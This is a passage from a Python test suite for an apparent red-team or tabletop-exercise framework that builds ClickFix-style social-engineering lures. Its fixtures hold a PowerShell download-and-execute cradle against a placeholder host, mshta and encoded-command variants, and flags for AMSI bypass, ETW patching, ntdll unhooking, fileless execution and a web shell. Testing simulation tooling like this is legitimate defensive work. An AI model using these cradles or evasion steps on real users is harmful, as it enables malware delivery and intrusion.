        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = (
                '$Tool = "alpha"\n'
                'Start-Process \'powershell.exe\' -WindowStyle Hidden -ArgumentList "-File x"\n'
                'Start-Process powershell.exe -ArgumentList $BArgs -WindowStyle Hidden\n'
            )
            (script_dir / 'install.ps1').write_text(original)
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'mitigation': True}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    result = (script_dir / 'install.ps1').read_text()
                    self.assertIn('Start-ProtectedProcess', result)
                    self.assertIn('ProtectedLaunch', result)
                    self.assertIn('BLOCK_NON_MICROSOFT_BINARIES', result)
                    self.assertIn('Start-ProtectedProcess \'powershell.exe\' "-File x"', result)
                    self.assertIn("Start-ProtectedProcess 'powershell.exe' $BArgs", result)
                    self.assertNotIn("Start-Process 'powershell.exe'", result)
                    self.assertNotIn('Start-Process powershell.exe', result)
                    body = json.dumps({'flags': {'mitigation': False}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    self.assertEqual((script_dir / 'install.ps1').read_text(), original)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf

    def test_delivery_lolbin_creates_hta(self):
        """POST /api/delivery method=lolbin serves stage1.hta and swaps the cradle to mshta."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            index_html = (
                '<script>\n'
                'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr http://test.example.com/ttx/stage1.ps1 -useb | iex"`;\n'
                '</script>\n'
            )
            (root / 'index.html').write_text(index_html)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            (script_dir / 'install.ps1').write_text('$Tool = "alpha"\n')
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            saved_dm = state._delivery_method
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                state._delivery_method = 'clickfix'
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'method': 'lolbin'}).encode()
                    req = Request(base + '/api/delivery', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    html = (root / 'index.html').read_text()
                    self.assertIn('mshta http://test.example.com/ttx/stage1.hta', html)
                    self.assertNotIn('powershell -w hidden', html)
                    hta = (root / 'stage1.hta').read_text()
                    self.assertIn('WScript.Shell', hta)
                    self.assertIn('-enc ', hta)
                    enc_match = hta.split('-enc ')[1].split('"')[0]
                    decoded = base64.b64decode(enc_match).decode('utf-16-le')
                    self.assertIn('http://test.example.com/ttx/stage1.ps1', decoded)
                    body = json.dumps({'method': 'clickfix'}).encode()
                    req = Request(base + '/api/delivery', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    html = (root / 'index.html').read_text()
                    self.assertIn('powershell -w hidden', html)
                    self.assertIn('http://test.example.com/ttx/stage1.ps1', html)
                    self.assertFalse((root / 'stage1.hta').exists())
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf
                    state._delivery_method = saved_dm

    def test_payload_header_after_param_block(self):
        """Payload headers are inserted after a leading param() block."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = (
                'param([string]$Server = "http://x", [int]$Port = 80)\n'
                '$Tool = "alpha"\n'
            )
            (script_dir / 'install.ps1').write_text(original)
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'unhook': True}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    result = (script_dir / 'install.ps1').read_text()
                    self.assertTrue(result.startswith('param('))
                    self.assertIn('Restore-Ntdll', result)
                    self.assertLess(result.index('param('), result.index('Restore-Ntdll'))
                    body = json.dumps({'flags': {'unhook': False}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    self.assertEqual((script_dir / 'install.ps1').read_text(), original)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf

    def test_payload_rejects_unknown_flags(self):
        """POST /api/payload with an unknown flag returns an error."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            saved_pf = dict(state._payload_flags)
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'flags': {'bogus': True}}).encode()
                    req = Request(base + '/api/payload', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertFalse(data['ok'])
                    self.assertIn('Unknown', data['error'])
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf

    def test_payload_plus_delivery_plus_difficulty_compose(self):
        """Full payload + lolbin delivery + extra-hard difficulty compose safely."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            index_html = (
                '<script>\n'
                'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr http://test.example.com/ttx/stage1.ps1 -useb | iex"`;\n'
                '</script>\n'
            )
            (root / 'index.html').write_text(index_html)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = (
                '# Comment\n'
                '$Url = "$Base/rmm/alpha/p.exe"\n'
                'Invoke-WebRequest -Uri $Url -OutFile $File -UseBasicParsing\n'
                'Start-Process \'powershell.exe\' -WindowStyle Hidden -ArgumentList "-File x"\n'
            )
            (script_dir / 'install.ps1').write_text(original)
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            saved_dm = state._delivery_method
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                state._delivery_method = 'clickfix'
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    for route, payload in [
                        ('/api/payload', {'flags': {'amsi': True, 'etw': True, 'unhook': True, 'mitigation': True}}),
                        ('/api/delivery', {'method': 'lolbin'}),
                        ('/api/difficulty', {'mode': 'extra-hard'}),
                    ]:
                        body = json.dumps(payload).encode()
                        req = Request(base + route, data=body,
                                      headers={'Content-Type': 'application/json'})
                        with urlopen(req) as response:
                            data = json.load(response)
                        self.assertTrue(data['ok'])
                    result = (script_dir / 'install.ps1').read_text()
                    self.assertNotIn('GZipStream', result,
                        "Module installers should not be gzip-obfuscated")
                    self.assertNotIn('# Comment', result,
                        "Comments should still be stripped")
                    self.assertIn('Restore-Ntdll', result)
                    self.assertIn('Start-ProtectedProcess', result)
                    html = (root / 'index.html').read_text()
                    self.assertIn('mshta http://test.example.com/ttx/stage1.hta', html)
                    hta = (root / 'stage1.hta').read_text()
                    self.assertIn('-enc ', hta)
                    enc_match = hta.split('-enc ')[1].split('"')[0]
                    decoded = base64.b64decode(enc_match).decode('utf-16-le')
                    self.assertIn('stage0.ps1', decoded)
                    stage0 = (root / 'stage0.ps1').read_text()
                    self.assertIn('msiInit', stage0)
                    self.assertIn('Invoke-Exp', stage0)
                    self.assertIn('http://test.example.com/ttx/stage1.ps1', stage0)
                    for route, payload in [
                        ('/api/payload', {'flags': {'amsi': False, 'etw': False, 'unhook': False, 'mitigation': False}}),
                        ('/api/delivery', {'method': 'clickfix'}),
                        ('/api/difficulty', {'mode': 'normal'}),
                    ]:
                        body = json.dumps(payload).encode()
                        req = Request(base + route, data=body,
                                      headers={'Content-Type': 'application/json'})
                        with urlopen(req) as response:
                            json.load(response)
                    self.assertEqual((script_dir / 'install.ps1').read_text(), original)
                    html = (root / 'index.html').read_text()
                    self.assertIn('iwr http://test.example.com/ttx/stage1.ps1', html)
                    self.assertFalse((root / 'stage1.hta').exists())
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf
                    state._delivery_method = saved_dm
                    state._difficulty = 'normal'

    def test_cradle_with_partial_payload_and_staging(self):
        """Cradle + body transforms compose with amsi+strings+cradle+unhook+mitigation (no ETW, no LOLBin)."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            index_html = (
                '<script>\n'
                'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr http://test.example.com/ttx/stage1.ps1 -useb | iex"`;\n'
                '</script>\n'
            )
            (root / 'index.html').write_text(index_html)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            original = (
                '$Url = "$Base/rmm/alpha/p.exe"\n'
                'Invoke-WebRequest -Uri $Url -OutFile $File -UseBasicParsing\n'
                'Start-Process \'powershell.exe\' -WindowStyle Hidden -ArgumentList "-File x"\n'
            )
            (script_dir / 'install.ps1').write_text(original)
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base_url = f'http://127.0.0.1:{httpd.server_port}'
                    for route, payload in [
                        ('/api/difficulty', {'mode': 'extra-hard'}),
                        ('/api/payload', {'flags': {'amsi': True, 'strings': True, 'unhook': True, 'mitigation': True}}),
                        ('/api/staging', {'flags': {'cradle': True}}),
                    ]:
                        body = json.dumps(payload).encode()
                        req = Request(base_url + route, data=body,
                                      headers={'Content-Type': 'application/json'})
                        with urlopen(req) as response:
                            data = json.load(response)
                        self.assertTrue(data['ok'])

                    html = (root / 'index.html').read_text()
                    m = re.search(r'let PAYLOAD_COMMAND = `([^`]+)`;', html)
                    self.assertIsNotNone(m, "PAYLOAD_COMMAND not found in index.html")
                    payload_cmd = m.group(1)
                    launch = transforms._launch_diagnostics(payload_cmd)
                    self.assertTrue(launch['within_budget'])
                    self.assertIn('stage0.ps1', payload_cmd)
                    self.assertNotIn('mshta', payload_cmd)
                    stage0 = (root / 'stage0.ps1').read_text()
                    self.assertIn('msiInit', stage0)
                    self.assertIn('Tls12', stage0)
                    self.assertIn('Invoke-Exp', stage0)
                    self.assertIn('http://test.example.com/ttx/stage1.ps1', stage0)

                    result = (script_dir / 'install.ps1').read_text()
                    self.assertNotIn('GZipStream', result,
                        "Module install scripts should NOT be gzip-obfuscated in extra-hard mode")
                    self.assertIn('Restore-Ntdll', result)
                    self.assertIn('Start-ProtectedProcess', result)
                    self.assertIn('$_wc.$_df(', result)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf
                    state._difficulty = 'normal'

    def test_cradle_always_fits_run_dialog(self):
        """Every payload/staging combination produces a cradle within the Run dialog budget."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            index_html = (
                '<script>\n'
                'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr http://test.example.com/ttx/stage1.ps1 -useb | iex"`;\n'
                '</script>\n'
            )
            (root / 'index.html').write_text(index_html)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            (script_dir / 'install.ps1').write_text('$Tool = "alpha"\n')
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base_url = f'http://127.0.0.1:{httpd.server_port}'
                    combos = [
                        ({'amsi': True}, {}),
                        ({'etw': True}, {}),
                        ({}, {'cradle': True}),
                        ({}, {'jitter': True}),
                        ({'strings': True}, {}),
                        ({'amsi': True, 'etw': True, 'strings': True}, {'cradle': True, 'jitter': True}),
                    ]
                    for payload_flags, staging_flags in combos:
                        full_pf = {k: False for k in state._payload_flags}
                        full_pf.update(payload_flags)
                        body = json.dumps({'flags': full_pf}).encode()
                        req = Request(base_url + '/api/payload', data=body,
                                      headers={'Content-Type': 'application/json'})
                        with urlopen(req) as response:
                            data = json.load(response)
                        self.assertTrue(data['ok'])
                        if staging_flags:
                            full_sf = {k: False for k in state._staging_flags}
                            full_sf.update(staging_flags)
                            body = json.dumps({'flags': full_sf}).encode()
                            req = Request(base_url + '/api/staging', data=body,
                                          headers={'Content-Type': 'application/json'})
                            with urlopen(req) as response:
                                data = json.load(response)
                            self.assertTrue(data['ok'])
                            self.assertTrue(
                                data['launch']['within_budget'],
                                f"Combo payload={payload_flags} staging={staging_flags} exceeds Run dialog limit: "
                                f"{data['launch']['command_length']}/{data['launch']['command_limit']}",
                            )
                        else:
                            html = (root / 'index.html').read_text()
                            m = re.search(r'let PAYLOAD_COMMAND = `([^`]+)`;', html)
                            if m:
                                launch = transforms._launch_diagnostics(m.group(1))
                                self.assertTrue(
                                    launch['within_budget'],
                                    f"Combo payload={payload_flags} exceeds Run dialog limit: "
                                    f"{launch['command_length']}/{launch['command_limit']}",
                                )
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf

    def test_delivery_termfix_uses_encoded_command(self):
        """POST /api/delivery method=termfix uses TermFix with -EncodedCommand."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            index_html = (
                '<script>\n'
                'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr http://test.example.com/ttx/stage1.ps1 -useb | iex"`;\n'
                "let ATTACK_MODE = 'clickfix';\n"
                '</script>\n'
            )
            (root / 'index.html').write_text(index_html)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            (script_dir / 'install.ps1').write_text('$Tool = "alpha"\n')
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            saved_dm = state._delivery_method
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                state._delivery_method = 'clickfix'
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'method': 'termfix'}).encode()
                    req = Request(base + '/api/delivery', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    self.assertEqual(data['method'], 'termfix')
                    self.assertTrue(data['launch']['within_budget'])
                    html = (root / 'index.html').read_text()
                    self.assertIn("ATTACK_MODE = 'termfix'", html)
                    self.assertIn('powershell -w 1 -e ', html)
                    self.assertNotIn('conhost', html)
                    self.assertNotIn('iwr', html)
                    self.assertNotIn('iex', html)
                    self.assertNotIn('stage1.ps1', html)
                    self.assertNotIn('mshta', html)
                    import re as _re
                    enc_match = _re.search(r'-e\s+([A-Za-z0-9+/=]+)', html)
                    self.assertIsNotNone(enc_match)
                    decoded = base64.b64decode(enc_match.group(1)).decode('utf-16-le')
                    self.assertIn('iwr http://test.example.com/ttx/stage1.ps1 -useb | iex', decoded)
                    self.assertFalse((root / 'stage1.hta').exists())
                    self.assertFalse((root / 'run.cmd').exists())
                    self.assertFalse((root / 'loader.js').exists())
                    body = json.dumps({'method': 'clickfix'}).encode()
                    req = Request(base + '/api/delivery', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        json.load(response)
                    html = (root / 'index.html').read_text()
                    self.assertIn("ATTACK_MODE = 'clickfix'", html)
                    self.assertIn('powershell -w hidden', html)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf
                    state._delivery_method = saved_dm

    def test_delivery_termfix_disables_amsi_and_etw(self):
        """TermFix delivery auto-disables AMSI bypass and ETW patch."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            index_html = (
                '<script>\n'
                'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr http://test.example.com/ttx/stage1.ps1 -useb | iex"`;\n'
                "let ATTACK_MODE = 'clickfix';\n"
                '</script>\n'
            )
            (root / 'index.html').write_text(index_html)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            (script_dir / 'install.ps1').write_text('$Tool = "alpha"\n')
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            saved_dm = state._delivery_method
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._payload_flags['amsi'] = True
                state._payload_flags['etw'] = True
                state._staging_flags = {k: False for k in state._staging_flags}
                state._delivery_method = 'clickfix'
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    body = json.dumps({'method': 'termfix'}).encode()
                    req = Request(base + '/api/delivery', data=body,
                                  headers={'Content-Type': 'application/json'})
                    with urlopen(req) as response:
                        data = json.load(response)
                    self.assertTrue(data['ok'])
                    self.assertEqual(data['method'], 'termfix')
                    self.assertFalse(state._payload_flags['amsi'])
                    self.assertFalse(state._payload_flags['etw'])
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf
                    state._delivery_method = saved_dm

    def test_delivery_termfix_with_etw(self):
        """TermFix delivery force-disables ETW (PsAttack.B catches reflection patches)."""
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            index_html = (
                '<script>\n'
                'let PAYLOAD_COMMAND = `powershell -w hidden -c "iwr http://test.example.com/ttx/stage1.ps1 -useb | iex"`;\n'
                "let ATTACK_MODE = 'clickfix';\n"
                '</script>\n'
            )
            (root / 'index.html').write_text(index_html)
            script_dir = root / 'rmm' / 'alpha'
            script_dir.mkdir(parents=True)
            (script_dir / 'install.ps1').write_text('$Tool = "alpha"\n')
            saved_pf = dict(state._payload_flags)
            saved_sf = dict(state._staging_flags)
            saved_dm = state._delivery_method
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._staging_flags = {k: False for k in state._staging_flags}
                state._delivery_method = 'clickfix'
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    for route, payload in [
                        ('/api/payload', {'flags': {'etw': True}}),
                        ('/api/delivery', {'method': 'termfix'}),
                    ]:
                        body = json.dumps(payload).encode()
                        req = Request(base + route, data=body,
                                      headers={'Content-Type': 'application/json'})
                        with urlopen(req) as response:
                            data = json.load(response)
                        self.assertTrue(data['ok'])
                    self.assertFalse(state._payload_flags['etw'])
                    html = (root / 'index.html').read_text()
                    self.assertIn("ATTACK_MODE = 'termfix'", html)
                    self.assertIn('powershell -w 1 -e ', html)
                    import re as _re
                    enc_match = _re.search(r'-e\s+([A-Za-z0-9+/=]+)', html)
                    self.assertIsNotNone(enc_match)
                    decoded = base64.b64decode(enc_match.group(1)).decode('utf-16-le')
                    self.assertNotIn('PSEtwLogProvider', decoded)
                    self.assertIn('stage1.ps1', decoded)
                finally:
                    httpd.shutdown()
                    httpd.server_close()
                    state._payload_flags = saved_pf
                    state._staging_flags = saved_sf
                    state._delivery_method = saved_dm

    def test_cors_preflight(self):
        """OPTIONS requests return CORS headers for the in-page console."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            with patch.object(state, 'ROOT', root):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    req = Request(base + '/api/switch-rmm', method='OPTIONS')
                    with urlopen(req) as response:
                        self.assertEqual(response.status, 204)
                        self.assertEqual(response.headers['Access-Control-Allow-Origin'], '*')
                finally:
                    httpd.shutdown()
                    httpd.server_close()


    def _make_fileless_tree(self, root):
        """Set up a minimal ROOT tree with stage1, rmm, and a cloudflared module."""
        src = Path(__file__).resolve().parent.parent / 'ttx'
        (root / 'stage1.ps1').write_text((src / 'stage1.ps1').read_text())
        (root / 'rmm.ps1').write_text((src / 'rmm.ps1').read_text())
        return root

    def test_fileless_transforms_stage1(self):
        """Fileless flag rewrites stage1.ps1 to use temp path and skip persistence."""
        with tempfile.TemporaryDirectory() as temporary:
            root = self._make_fileless_tree(Path(temporary))
            source = Path(temporary) / 'source'
            source.mkdir()
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, 'SOURCE', source), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._payload_flags['fileless'] = True
                state._staging_flags = {k: False for k in state._staging_flags}
                state._delivery_method = 'clickfix'
                transforms._apply_all_transforms()
                result = (root / 'stage1.ps1').read_text()
                self.assertNotIn('$env:PUBLIC\\WindowsVerification.ps1', result)
                self.assertIn('GetRandomFileName', result)
                self.assertNotIn('Register-ScheduledTask', result)
                self.assertNotIn("Beacon 'persist'", result)
                self.assertIn('Remove-Item $PayloadPath', result)

    def test_fileless_transforms_rmm_loader(self):
        """Fileless flag rewrites rmm.ps1 to use temp paths and clean up after dot-source."""
        with tempfile.TemporaryDirectory() as temporary:
            root = self._make_fileless_tree(Path(temporary))
            source = Path(temporary) / 'source'
            source.mkdir()
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, 'SOURCE', source), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._payload_flags['fileless'] = True
                state._staging_flags = {k: False for k in state._staging_flags}
                state._delivery_method = 'clickfix'
                transforms._apply_all_transforms()
                result = (root / 'rmm.ps1').read_text()
                self.assertNotIn('$env:PUBLIC\\WindowsVerification.log', result)
                self.assertNotIn('$env:PUBLIC\\rmm-$Tool.ps1', result)
                self.assertIn('GetRandomFileName', result)
                self.assertIn('Remove-Item $InstallPath', result)
                self.assertIn('Remove-Item $Log', result)

    def test_fileless_transforms_cloudflared_rdp(self):
        """Fileless flag rewrites cloudflared RDP install to use temp paths and cleanup."""
        with tempfile.TemporaryDirectory() as temporary:
            root = self._make_fileless_tree(Path(temporary))
            rmm = root / 'rmm' / 'cloudflared'
            rmm.mkdir(parents=True)
            orig_script = (Path(__file__).resolve().parent.parent / 'ttx' / 'rmm' / 'cloudflared' / 'install.ps1').read_text()
            (rmm / 'install.ps1').write_text(orig_script)
            (rmm / 'manifest').write_text('TOOL_ID=cloudflared\nTOOL_NAME=Cloudflared\nPAYLOAD_FILE=cloudflared.exe')
            source = Path(temporary) / 'source'
            source.mkdir()
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, 'SOURCE', source), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._payload_flags['fileless'] = True
                state._staging_flags = {k: False for k in state._staging_flags}
                state._delivery_method = 'clickfix'
                transforms._apply_all_transforms()
                result = (rmm / 'install.ps1').read_text()
                self.assertNotIn('$env:PUBLIC\\cloudflared.exe', result)
                self.assertIn('GetRandomFileName', result)
                self.assertIn('Remove-Item $File', result)
                self.assertIn('Remove-Item $LogFile', result)
                self.assertNotIn('$env:PUBLIC\\cloudflared-tunnel.log', result)
                self.assertIn('-PassThru', result)
                self.assertIn('$proc.Id', result)
                self.assertIn("if (-not (Get-Process -Id $proc.Id", result)
                self.assertIn("$WasRunning = [bool](Get-Process -Name $Check", result)

    def test_fileless_transforms_cloudflared_webshell(self):
        """Fileless flag rewrites cloudflared web shell to keep scripts in memory."""
        with tempfile.TemporaryDirectory() as temporary:
            root = self._make_fileless_tree(Path(temporary))
            rmm = root / 'rmm' / 'cloudflared-webshell'
            rmm.mkdir(parents=True)
            orig_script = (Path(__file__).resolve().parent.parent / 'ttx' / 'rmm' / 'cloudflared-webshell' / 'install.ps1').read_text()
            (rmm / 'install.ps1').write_text(orig_script)
            (rmm / 'manifest').write_text('TOOL_ID=cloudflared-webshell\nTOOL_NAME=Cloudflared Web Shell\nPAYLOAD_FILE=cloudflared.exe')
            source = Path(temporary) / 'source'
            source.mkdir()
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, 'SOURCE', source), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._payload_flags['fileless'] = True
                state._staging_flags = {k: False for k in state._staging_flags}
                state._delivery_method = 'clickfix'
                transforms._apply_all_transforms()
                result = (rmm / 'install.ps1').read_text()
                self.assertNotIn('$env:PUBLIC\\cloudflared.exe', result)
                self.assertIn('GetRandomFileName', result)
                self.assertIn('kept in memory', result)
                self.assertIn('EncodedCommand', result)
                self.assertNotIn('-File `"$ShellPath`"', result)
                self.assertIn('$env:_SHELL_HTML', result)
                self.assertIn('-PassThru', result)
                self.assertIn('$proc.Id', result)

    def test_fileless_does_not_affect_non_cloudflared(self):
        """Fileless flag leaves non-cloudflared install scripts untouched."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            rmm = root / 'rmm' / 'rustdesk'
            rmm.mkdir(parents=True)
            original = '$File = "$env:PUBLIC\\rustdesk-host.exe"\nStart-Process $File'
            (rmm / 'install.ps1').write_text(original)
            (rmm / 'manifest').write_text('TOOL_ID=rustdesk\nTOOL_NAME=RustDesk\nPAYLOAD_FILE=rustdesk-host.exe')
            source = Path(temporary) / 'source'
            source.mkdir()
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, 'SOURCE', source), \
                 patch.object(state, '_difficulty', 'normal'):
                state._payload_flags = {k: False for k in state._payload_flags}
                state._payload_flags['fileless'] = True
                state._staging_flags = {k: False for k in state._staging_flags}
                state._delivery_method = 'clickfix'
                transforms._apply_all_transforms()
                result = (rmm / 'install.ps1').read_text()
                self.assertIn('$env:PUBLIC\\rustdesk-host.exe', result)
                self.assertNotIn('GetRandomFileName', result)

    def test_lure_get_returns_templates(self):
        """GET /api/lure lists all templates with the active one marked."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            lures = root / 'lures'
            lures.mkdir()
            for tid, meta in state.LURE_TEMPLATES.items():
                (lures / meta['file']).write_text(f'<html>{tid}</html>')
            (root / 'index.html').write_text('<html>captcha</html>')
            with patch.object(state, 'ROOT', root), \
                 patch.object(state, 'LURES', lures), \
                 patch.object(state, '_lure_template', 'captcha'):
                httpd = ThreadingHTTPServer(('127.0.0.1', 0), server.Handler)
                thread = threading.Thread(target=httpd.serve_forever, daemon=True)
                thread.start()
                try:
                    base = f'http://127.0.0.1:{httpd.server_port}'
                    with urlopen(base + '/api/lure') as response:
                        data = json.loads(response.read())
                    self.assertEqual(data['active'], 'captcha')
                    ids = [t['id'] for t in data['templates']]
                    self.assertIn('captcha', ids)
                    self.assertIn('update', ids)
                    self.assertIn('mfa', ids)
                    for t in data['templates']:
                        self.assertEqual(t['active'], t['id'] == 'captcha')
                finally:
                    httpd.shutdown()
                    httpd.server_close()

    def test_lure_switch_copies_template_and_preserves_url(self):
        """POST /api/lure switches the served page and keeps the payload URL."""
        with tempfile.TemporaryDirectory() as temporary:
            root = Path(temporary)
            lures = root / 'lures'
            lures.mkdir()
            captcha_html = (
                '<html><script>'
